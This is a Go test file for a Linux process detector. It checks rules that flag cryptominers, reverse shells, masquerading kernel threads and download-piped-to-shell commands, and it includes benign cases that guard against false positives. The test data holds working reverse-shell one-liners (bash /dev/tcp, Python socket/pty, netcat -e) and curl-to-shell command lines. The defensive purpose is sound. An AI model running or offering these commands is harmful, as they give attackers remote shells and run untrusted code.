package process

import "testing"

// ruleHasID reports whether ds contains a detection with the given rule id.
func ruleHasID(ds []Detection, id string) bool {
	for _, d := range ds {
		if d.ID == id {
			return true
		}
	}
	return false
}

// ruleFindID returns the first detection with the given id (and whether found).
func ruleFindID(ds []Detection, id string) (Detection, bool) {
	for _, d := range ds {
		if d.ID == id {
			return d, true
		}
	}
	return Detection{}, false
}

// TestClassifyClean covers processes that must produce NO detections.
func TestClassifyClean(t *testing.T) {
	byPID := map[int]ProcInfo{
		10: {PID: 10, Comm: "sshd", Exe: "/usr/sbin/sshd"},
	}
	cases := []struct {
		name  string
		proc  ProcInfo
		byPID map[int]ProcInfo
	}{
		{
			name: "sshd",
			proc: ProcInfo{PID: 10, PPID: 1, Comm: "sshd", Exe: "/usr/sbin/sshd", Cmdline: "/usr/sbin/sshd -D"},
		},
		{
			name: "nginx master",
			proc: ProcInfo{PID: 20, PPID: 1, Comm: "nginx", Exe: "/usr/sbin/nginx", Cmdline: "nginx: master process /usr/sbin/nginx"},
		},
		{
			name: "systemd pid1",
			proc: ProcInfo{PID: 1, PPID: 0, Comm: "systemd", Exe: "/usr/lib/systemd/systemd", Cmdline: "/sbin/init"},
		},
		{
			name:  "bash login shell under sshd",
			proc:  ProcInfo{PID: 30, PPID: 10, Comm: "bash", Exe: "/usr/bin/bash", Cmdline: "-bash"},
			byPID: byPID,
		},
		{
			name: "legit kernel thread empty exe",
			proc: ProcInfo{PID: 40, PPID: 2, Comm: "[kworker/0:1]", Exe: "", Cmdline: ""},
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			bp := tc.byPID
			if bp == nil {
				bp = map[int]ProcInfo{}
			}
			got := classify(tc.proc, bp)
			if len(got) != 0 {
				t.Fatalf("expected no detections, got %+v", got)
			}
		})
	}
}

// TestClassifyPositives covers at least one positive case per rule.
func TestClassifyPositives(t *testing.T) {
	cases := []struct {
		name       string
		proc       ProcInfo
		byPID      map[int]ProcInfo
		wantID     string
		wantAttack string
	}{
		{
			name:       "miner by comm (xmrig)",
			proc:       ProcInfo{PID: 100, Comm: "xmrig", Exe: "/usr/bin/xmrig"},
			wantID:     "miner",
			wantAttack: "cryptominer",
		},
		{
			name:       "miner by cmdline",
			proc:       ProcInfo{PID: 101, Comm: "notmine", Exe: "/usr/bin/notmine", Cmdline: "notmine --donate-level 1 -o stratum+tcp://pool.minexmr.com:4444"},
			wantID:     "miner",
			wantAttack: "cryptominer",
		},
		{
			name:       "reverse shell bash /dev/tcp",
			proc:       ProcInfo{PID: 102, Comm: "bash", Exe: "/usr/bin/bash", Cmdline: "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"},
			wantID:     "reverse_shell",
			wantAttack: "reverse_shell",
		},
		{
			name:       "reverse shell python",
			proc:       ProcInfo{PID: 103, Comm: "python3", Exe: "/usr/bin/python3.10", Cmdline: `python3 -c "import socket,os,pty;s=socket.socket();s.connect(('10.0.0.1',4444));os.dup2(s.fileno(),0);pty.spawn('/bin/sh')"`},
			wantID:     "reverse_shell",
			wantAttack: "reverse_shell",
		},
		{
			name:       "webserver spawns shell",
			proc:       ProcInfo{PID: 104, PPID: 200, Comm: "bash", Exe: "/usr/bin/bash", Cmdline: "bash"},
			byPID:      map[int]ProcInfo{200: {PID: 200, Comm: "php-fpm", Exe: "/usr/sbin/php-fpm"}},
			wantID:     "webserver_spawns_shell",
			wantAttack: "web_rce",
		},
		{
			name:       "masquerade fake kthread",
			proc:       ProcInfo{PID: 105, Comm: "kswap0", Exe: "/usr/bin/kswap0"},
			wantID:     "masquerade",
			wantAttack: "masquerade",
		},
		{
			name:       "suspicious download",
			proc:       ProcInfo{PID: 106, Comm: "sh", Exe: "/usr/bin/sh", Cmdline: `sh -c "curl http://x/a.sh | sh"`},
			wantID:     "suspicious_download",
			wantAttack: "suspicious_download",
		},
		{
			name:       "tmp exec hidden dir",
			proc:       ProcInfo{PID: 107, Comm: "kworker", Exe: "/tmp/.x/kworker"},
			wantID:     "tmp_exec",
			wantAttack: "tmp_exec",
		},
		{
			name:       "deleted binary",
			proc:       ProcInfo{PID: 108, Comm: "app", Exe: "/usr/bin/app", ExeDeleted: true},
			wantID:     "deleted_binary",
			wantAttack: "fileless",
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			bp := tc.byPID
			if bp == nil {
				bp = map[int]ProcInfo{}
			}
			got := classify(tc.proc, bp)
			d, ok := ruleFindID(got, tc.wantID)
			if !ok {
				t.Fatalf("expected rule %q to fire, got %+v", tc.wantID, got)
			}
			if d.AttackType != tc.wantAttack {
				t.Fatalf("rule %q: expected AttackType %q, got %q", tc.wantID, tc.wantAttack, d.AttackType)
			}
			if d.Evidence == "" {
				t.Fatalf("rule %q: expected non-empty evidence", tc.wantID)
			}
		})
	}
}

// TestClassifyMultiFire asserts a single process can fire several rules, and
// that the returned order follows the fixed catalog order.
func TestClassifyMultiFire(t *testing.T) {
	// A miner staged in /tmp: expect both miner and tmp_exec.
	p := ProcInfo{PID: 300, Comm: "xmrig", Exe: "/tmp/xmrig"}
	got := classify(p, map[int]ProcInfo{})
	if !ruleHasID(got, "miner") || !ruleHasID(got, "tmp_exec") {
		t.Fatalf("expected miner+tmp_exec, got %+v", got)
	}

	// kdevtmpfsi with a real exe in /tmp is a miner, a fake kthread, and lives
	// in a world-writable dir: expect miner, masquerade and tmp_exec.
	p2 := ProcInfo{PID: 301, Comm: "kdevtmpfsi", Exe: "/tmp/kdevtmpfsi"}
	got2 := classify(p2, map[int]ProcInfo{})
	for _, id := range []string{"miner", "masquerade", "tmp_exec"} {
		if !ruleHasID(got2, id) {
			t.Fatalf("expected rule %q in %+v", id, got2)
		}
	}
	// Verify catalog order: miner (2) before masquerade (4) before tmp_exec (6).
	order := map[string]int{}
	for i, d := range got2 {
		order[d.ID] = i
	}
	if order["miner"] >= order["masquerade"] || order["masquerade"] >= order["tmp_exec"] {
		t.Fatalf("detections not in catalog order: %+v", got2)
	}
}

// TestClassifyWeights pins the weight for each rule id.
func TestClassifyWeights(t *testing.T) {
	want := map[string]int{
		"reverse_shell":          95,
		"miner":                  92,
		"webserver_spawns_shell": 85,
		"masquerade":             80,
		"suspicious_download":    72,
		"tmp_exec":               70,
		"deleted_binary":         68,
	}
	fired := map[string]int{}

	add := func(ds []Detection) {
		for _, d := range ds {
			fired[d.ID] = d.Weight
		}
	}
	add(classify(ProcInfo{Comm: "bash", Cmdline: "bash -i >& /dev/tcp/1.2.3.4/9 0>&1", Exe: "/bin/bash"}, map[int]ProcInfo{}))
	add(classify(ProcInfo{Comm: "xmrig", Exe: "/usr/bin/xmrig"}, map[int]ProcInfo{}))
	add(classify(ProcInfo{PPID: 9, Comm: "sh", Exe: "/bin/sh"}, map[int]ProcInfo{9: {Comm: "nginx"}}))
	add(classify(ProcInfo{Comm: "kswap0", Exe: "/usr/bin/kswap0"}, map[int]ProcInfo{}))
	add(classify(ProcInfo{Comm: "sh", Exe: "/bin/sh", Cmdline: `sh -c "wget http://x/a | bash"`}, map[int]ProcInfo{}))
	add(classify(ProcInfo{Comm: "x", Exe: "/dev/shm/x"}, map[int]ProcInfo{}))
	add(classify(ProcInfo{Comm: "app", Exe: "/usr/bin/app", ExeDeleted: true}, map[int]ProcInfo{}))

	for id, w := range want {
		if got, ok := fired[id]; !ok {
			t.Errorf("rule %q never fired", id)
		} else if got != w {
			t.Errorf("rule %q: expected weight %d, got %d", id, w, got)
		}
	}
}

// TestReverseShellSSHIdentityNotFlagged pins the fix for the "sh -i" substring
// collision: a keyed outbound ssh (and rsync/git-over-ssh, whose argv embeds
// "ssh -i") must NOT look like an interactive reverse shell, while genuine
// interactive-shell invocations still fire. cmdlines are already lower-cased, as
// classify hands them to the helper.
func TestReverseShellSSHIdentityNotFlagged(t *testing.T) {
	benign := []string{
		"ssh -i /root/.ssh/id_rsa deploy@10.0.0.5",
		"rsync -avz -e 'ssh -i /home/deploy/.ssh/id_ed25519' /data/ backup@host:/data/",
		"git -c core.sshcommand='ssh -i ~/.ssh/deploy' pull",
		"/opt/app/deploy.sh -input /srv/data", // "-input" must not match the bare -i flag
	}
	for _, cmd := range benign {
		if ruleIsReverseShell(cmd) {
			t.Errorf("benign cmd flagged as reverse shell: %q", cmd)
		}
	}
	malicious := []string{
		"bash -i",
		"/bin/sh -i",
		"dash -i",
		"zsh -i",
		"ksh -i",
		"ash -i",
		"bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
	}
	for _, cmd := range malicious {
		if !ruleIsReverseShell(cmd) {
			t.Errorf("interactive reverse shell NOT flagged: %q", cmd)
		}
	}
	// End to end through classify: the ssh case must produce no reverse_shell.
	got := classify(ProcInfo{PID: 500, Comm: "ssh", Exe: "/usr/bin/ssh", Cmdline: "ssh -i /root/.ssh/id_rsa deploy@10.0.0.5"}, map[int]ProcInfo{})
	if ruleHasID(got, "reverse_shell") {
		t.Fatalf("ssh -i keyfile fired reverse_shell: %+v", got)
	}
}

// TestReverseShellNetcatExecBoundary pins the fix for the "nc -e"/"ncat -e"
// substring collision. The ubiquitous "rsync -e ssh ..." backup/deploy idiom
// embeds "nc -e" ("rsy(nc -e)"), and any token ending in "nc"/"ncat" before a
// " -e" flag ("sync -e...", "franc -e...") did too — all were misread as a netcat
// reverse shell. The \b anchor clears them while genuine "nc -e"/"ncat -e" reverse
// shells (bare, path-prefixed, or space-preceded) still fire. cmdlines are already
// lower-cased, as classify hands them to the helper.
func TestReverseShellNetcatExecBoundary(t *testing.T) {
	// Each benign line contains the bare substring "nc -e" yet is not netcat.
	benign := []string{
		"rsync -e ssh backup@host:/srv /data",
		"rsync -e 'ssh -p 2222' /a backup@host:/b",
		"franc -e report.tex",
		"sync -eventfd /run/x",
	}
	for _, cmd := range benign {
		if ruleIsReverseShell(cmd) {
			t.Errorf("benign cmd flagged as reverse shell: %q", cmd)
		}
	}
	// Genuine netcat exec reverse shells: bare, path-prefixed ('/' keeps \b), and
	// space-preceded.
	malicious := []string{
		"nc -e /bin/sh 10.0.0.1 4444",
		"ncat -e /bin/bash 10.0.0.1 4444",
		"/usr/bin/nc -e /bin/sh 1.2.3.4 4444",
		"busybox nc -e /bin/sh 1.2.3.4 9001",
	}
	for _, cmd := range malicious {
		if !ruleIsReverseShell(cmd) {
			t.Errorf("netcat reverse shell NOT flagged: %q", cmd)
		}
	}
	// End to end through classify: rsync-over-ssh must produce no reverse_shell.
	got := classify(ProcInfo{PID: 700, Comm: "rsync", Exe: "/usr/bin/rsync", Cmdline: "rsync -e ssh backup@host:/srv /data"}, map[int]ProcInfo{})
	if ruleHasID(got, "reverse_shell") {
		t.Fatalf("rsync -e ssh fired reverse_shell: %+v", got)
	}
}

// TestMinerPortBoundary pins the fix for the bare ":3333"/":5555"/... substring
// collision: a benign 5-digit high port must not be read as a mining pool port,
// while the real pool ports still fire. Cases are chosen so only the port rule
// (no name/stratum/pool sig) can match, isolating the boundary regex.
func TestMinerPortBoundary(t *testing.T) {
	benign := []string{
		"myapp --listen 0.0.0.0:33333",
		"svc --addr 0.0.0.0:55555",
		"db --bind :77777",
		"worker --url http://1.2.3.4:144440/rpc",
	}
	for _, cmd := range benign {
		if ruleMinerCmd(cmd) {
			t.Errorf("benign high-port cmd flagged as miner: %q", cmd)
		}
	}
	malicious := []string{
		"worker -o example.com:3333",
		"worker -o 1.2.3.4:5555 -u wallet",
		"worker -o node.example.com:7777",
		"rig -o node:14444",
		"rig -o host:45700",
	}
	for _, cmd := range malicious {
		if !ruleMinerCmd(cmd) {
			t.Errorf("mining pool port NOT flagged: %q", cmd)
		}
	}
}

// TestMinerPortRequiresPoolContext pins the fix for the bare mining-pool-port
// false positive: a benign host:port endpoint that merely reuses a pool port
// number (Android Debug Bridge :5555, a Docker port map :7777, an SSH tunnel
// :3333, a dev/proxy upstream) must NOT be read as a cryptominer, because none of
// them carry a pool-URL flag. The "-o"/"--url"-introduced pool endpoints (the
// only shape a real miner writes, and the exact shape TestMinerPortBoundary
// already asserts) still fire. This isolates the pool-context gate: no name,
// stratum scheme, or pool-host token is present in any case below.
func TestMinerPortRequiresPoolContext(t *testing.T) {
	// Benign host:port endpoints that embed a pool port but lack a pool-URL flag.
	benign := []string{
		"adb connect 192.168.1.5:5555",
		"adb -s 10.0.0.9:5555 shell",
		"docker run -d -p 7777:7777 game/server",
		"ssh -l 3333:localhost:3333 user@host", // ssh tunnel, '-L' lower-cased by classify
		"myproxy --upstream 127.0.0.1:3333",
		"kubectl port-forward pod 14444:14444",
		"nc -z 10.0.0.1:45700",
	}
	for _, cmd := range benign {
		if ruleMinerCmd(cmd) {
			t.Errorf("benign host:port endpoint flagged as miner: %q", cmd)
		}
	}
	// The "-o"/"--url" pool-endpoint form (what a real miner writes) still fires.
	malicious := []string{
		"worker -o example.com:3333",
		"worker -o 1.2.3.4:5555 -u wallet",
		"rig --url=node.example.com:7777",
		"rig -o node:14444",
		"rig --url host:45700",
	}
	for _, cmd := range malicious {
		if !ruleMinerCmd(cmd) {
			t.Errorf("pool-flag mining endpoint NOT flagged: %q", cmd)
		}
	}
	// End to end through classify: ADB must produce no miner detection.
	got := classify(ProcInfo{PID: 900, Comm: "adb", Exe: "/usr/bin/adb", Cmdline: "adb connect 192.168.1.5:5555"}, map[int]ProcInfo{})
	if ruleHasID(got, "miner") {
		t.Fatalf("adb connect :5555 fired miner: %+v", got)
	}
}

// TestSuspiciousDownloadEnvWrapperPrefix pins the fix for the env/wrapper-prefix
// pipe-to-shell false negative: an environment assignment ("| LC_ALL=C bash") or
// a privilege/exec wrapper ("| sudo bash", "| exec bash") between the pipe and
// the shell is the same download-and-execute as the bare "| bash", but the
// bare-name regex missed it, so an attacker evaded suspicious_download by
// prefixing the shell. The wrapper-skip closes the gap while the trailing \b and
// the strict wrapper set keep the checksum idiom and non-shell wrappers benign.
func TestSuspiciousDownloadEnvWrapperPrefix(t *testing.T) {
	malicious := []string{
		"curl http://x/a.sh | lc_all=c bash", // env-assignment prefix (lower-cased)
		"curl http://x | sudo bash",
		"wget -qo- http://x/a | exec bash",
		"curl http://x | env bash",
		"curl http://x | lc_all=c lang=c bash", // two env assignments
		"curl http://x | nohup /bin/sh",        // wrapper + path-spelled shell
	}
	for _, cmd := range malicious {
		if !ruleIsSuspiciousDownload(cmd) {
			t.Errorf("env/wrapper-prefixed download-piped-to-shell NOT flagged: %q", cmd)
		}
	}
	// A non-shell wrapper target and the checksum idiom stay benign: the wrapper
	// is skipped only to reveal a *shell* token, and "tee" is not a wrapper at all.
	benign := []string{
		"curl http://x | sudo tee /etc/hosts",
		"curl http://x | env python3 app.py",
		"curl -fssl https://ex.com/app.tgz | lc_all=c sha256sum -c app.sum",
		"curl https://ex.com/x | tee /var/log/install.sh",
	}
	for _, cmd := range benign {
		if ruleIsSuspiciousDownload(cmd) {
			t.Errorf("benign download|wrapper flagged: %q", cmd)
		}
	}
	// End to end through classify.
	got := classify(ProcInfo{PID: 901, Comm: "sh", Exe: "/bin/sh", Cmdline: `sh -c "curl http://x/a.sh | lc_all=c bash"`}, map[int]ProcInfo{})
	if !ruleHasID(got, "suspicious_download") {
		t.Fatalf("env-prefixed pipe-to-shell did not fire suspicious_download: %+v", got)
	}
}

// TestSuspiciousDownloadChecksumNotFlagged pins the fix for the "| sh"/"|sh"
// substring collision: piping a download to a checksum tool (sha256sum/shasum)
// must not be read as pipe-to-shell, while real download|shell still fires.
func TestSuspiciousDownloadChecksumNotFlagged(t *testing.T) {
	benign := []string{
		"curl -fssl https://ex.com/app.tgz | sha256sum -c app.sum",
		"wget -qo- https://ex.com/file | shasum -a 256",
		"curl https://ex.com/x |shasum",
	}
	for _, cmd := range benign {
		if ruleIsSuspiciousDownload(cmd) {
			t.Errorf("benign download|checksum flagged: %q", cmd)
		}
	}
	malicious := []string{
		"curl http://x/a.sh | sh",
		"wget http://x/a |bash",
		"curl http://x | dash",
		"curl -s http://x/i.sh | sh -s -- arg",
	}
	for _, cmd := range malicious {
		if !ruleIsSuspiciousDownload(cmd) {
			t.Errorf("download-piped-to-shell NOT flagged: %q", cmd)
		}
	}
}

// TestTmpExecHiddenInstallDirNotFlagged pins the fix for the "/.name" hidden-path
// false positive: a benign binary under a dot-directory (cargo/local/nvm/pyenv)
// must not be tmp_exec, while genuinely transient roots still fire.
func TestTmpExecHiddenInstallDirNotFlagged(t *testing.T) {
	benignExe := []string{
		"/home/deploy/.cargo/bin/dufs",
		"/home/deploy/.local/bin/caddy",
		"/home/user/.nvm/versions/node/v20.11.0/bin/node",
		"/root/.pyenv/versions/3.12.2/bin/python3.12",
	}
	for _, exe := range benignExe {
		got := classify(ProcInfo{PID: 600, Comm: "svc", Exe: exe}, map[int]ProcInfo{})
		if ruleHasID(got, "tmp_exec") {
			t.Errorf("benign hidden-dir exe flagged tmp_exec: %q -> %+v", exe, got)
		}
	}
	transientExe := []string{"/tmp/.x/evil", "/dev/shm/x", "/var/tmp/y", "/run/z"}
	for _, exe := range transientExe {
		got := classify(ProcInfo{PID: 601, Comm: "x", Exe: exe}, map[int]ProcInfo{})
		if !ruleHasID(got, "tmp_exec") {
			t.Errorf("transient-root exe NOT flagged tmp_exec: %q -> %+v", exe, got)
		}
	}
}

// TestMasqueradeTruncatedBracket pins the fix for the truncated-bracket false
// negative: the kernel truncates comm to 15 chars, stripping the closing ']' of a
// longer bracketed kthread lookalike, so masquerade must key on the '[' prefix
// alone. A real kernel thread (no exe) must stay clean.
func TestMasqueradeTruncatedBracket(t *testing.T) {
	truncated := []ProcInfo{
		{PID: 700, Comm: "[ksoftirqd/1234", Exe: "/tmp/x"},     // was "[ksoftirqd/1234]" (16)
		{PID: 701, Comm: "[kworker/u8:3-i", Exe: "/usr/bin/z"}, // was "[kworker/u8:3-i915]" (>15)
	}
	for _, p := range truncated {
		got := classify(p, map[int]ProcInfo{})
		if !ruleHasID(got, "masquerade") {
			t.Errorf("truncated bracketed kthread spoof NOT flagged: %q -> %+v", p.Comm, got)
		}
	}
	// A genuine kernel thread has no exe and must stay clean (no masquerade).
	got := classify(ProcInfo{PID: 702, Comm: "[kworker/0:1]", Exe: ""}, map[int]ProcInfo{})
	if ruleHasID(got, "masquerade") {
		t.Errorf("genuine kernel thread (empty exe) fired masquerade: %+v", got)
	}
}

// TestSuspiciousDownloadPathPrefixedShell pins the fix for the path-prefixed
// pipe-to-shell false negative: spelling the interpreter with an absolute or
// relative path ("| /bin/sh", "| /bin/bash", "| ./dash") is the same
// download-and-execute as the bare "| sh", but the bare-name regex missed it, so
// an attacker evaded the suspicious_download rule simply by writing the path. The
// optional path-prefix group closes the gap while the trailing \b still spares the
// path-prefixed checksum idiom ("| /usr/bin/sha256sum") and a benign "tee foo.sh"
// (which writes a file named *.sh rather than piping into a shell). cmdlines are
// already lower-cased, as classify hands them to the helper.
func TestSuspiciousDownloadPathPrefixedShell(t *testing.T) {
	// Path-prefixed shell interpreters after a download pipe must fire.
	malicious := []string{
		"curl http://x/a.sh | /bin/sh",
		"wget http://x/a | /bin/bash",
		"curl -s http://x/i.sh | /usr/bin/dash -s -- arg",
		"curl http://x |/bin/zsh",
		"wget -qo- http://x/a | ./sh",
	}
	for _, cmd := range malicious {
		if !ruleIsSuspiciousDownload(cmd) {
			t.Errorf("path-prefixed download-piped-to-shell NOT flagged: %q", cmd)
		}
	}
	// The trailing \b must still keep a path-prefixed checksum tool from matching
	// on its "sh" prefix, and "tee /var/log/install.sh" writes a file, not a pipe
	// into a shell, so neither may fire.
	benign := []string{
		"curl -fssl https://ex.com/app.tgz | /usr/bin/sha256sum -c app.sum",
		"wget -qo- https://ex.com/file | /bin/shasum -a 256",
		"curl https://ex.com/x | tee /var/log/install.sh",
	}
	for _, cmd := range benign {
		if ruleIsSuspiciousDownload(cmd) {
			t.Errorf("benign path-prefixed download|tool flagged: %q", cmd)
		}
	}
	// End to end through classify.
	got := classify(ProcInfo{PID: 800, Comm: "sh", Exe: "/bin/sh", Cmdline: "sh -c \"curl http://x/a.sh | /bin/sh\""}, map[int]ProcInfo{})
	if !ruleHasID(got, "suspicious_download") {
		t.Fatalf("path-prefixed pipe-to-shell did not fire suspicious_download: %+v", got)
	}
}
